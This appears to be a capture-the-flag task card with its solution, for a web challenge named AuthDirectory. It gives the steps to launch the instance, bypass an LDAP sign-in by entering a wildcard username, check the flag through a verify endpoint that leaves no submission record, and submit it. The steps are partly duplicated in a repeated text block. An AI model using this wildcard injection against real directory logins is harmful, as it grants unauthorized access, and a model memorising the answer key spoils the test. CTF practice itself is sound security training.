# CTFARENA-087 — AuthDirectory — Corporate Directory Sign-In
- Category: web
- Difficulty: medium
- Tags: owasp_2025_a03, injection, ldap, python-flask
- Prior outcome: unknown

## Task
AuthDirectory is the corporate directory sign-in for the support
tools. The on-call operator's profile pins a recovery codex the
rotation depends on. Recover the operator's recovery codex.


## Verified approach
1. 启动实例并等到 `ready`： ``` python -c "import _ctfy_instance as c; print(c.launch('CTFARENA-087', competition_id='<hex>'))" ``` 2. 用通配符登录： ``` POST /login Content-Type: application/x-www-form-urlencoded username=*&password: <redacted> ``` 3. 响应体首页出现 `Rotation codex — FLAG{...}`，即为目标。 4. 免费校验（不写提交记录）： ``` python -c "import _ctfy_instance as c; st,d=c.req('POST','/instances/<iid>/verify-answer',{'question_id':'flag','answer':'<CANDIDATE>'},timeout=40); print(st,d)" ``` 5. 确认 `correct=true` 后提交： ``` python -c "import _ctfy_instance as c; print(c.submit_flag('<iid>','<FLAG>',question_id='flag'))" ``` ```text AuthDirectory is the corporate directory sign-in for the support tools. The on-call operator's profile pins a recovery codex the rotation depends on. Recover the operator's recovery codex. POST /login username=*&password: <redacted> Rotation codex — FLAG{redacted} python -c "import _ctfy_instance as c; print(c.launch('CTFARENA-087', competition_id='<hex>'))" POST /login Content-Type: application/x-www-form-urlencoded username=*&password: <redacted> python -c "import _ctfy_instance as c; st,d=c.req('POST','/instances/<iid>/verify-answer',{'question_id':'flag','answer':'<CANDIDATE>'},timeout=40); print(st,d)" python -c "import _ctfy_instance as c; print(c.submit_flag('<iid>','<FLAG>',question_id='flag'))" ```

## Key requests
```text
POST /login
Content-Type: application/x-www-form-urlencoded
```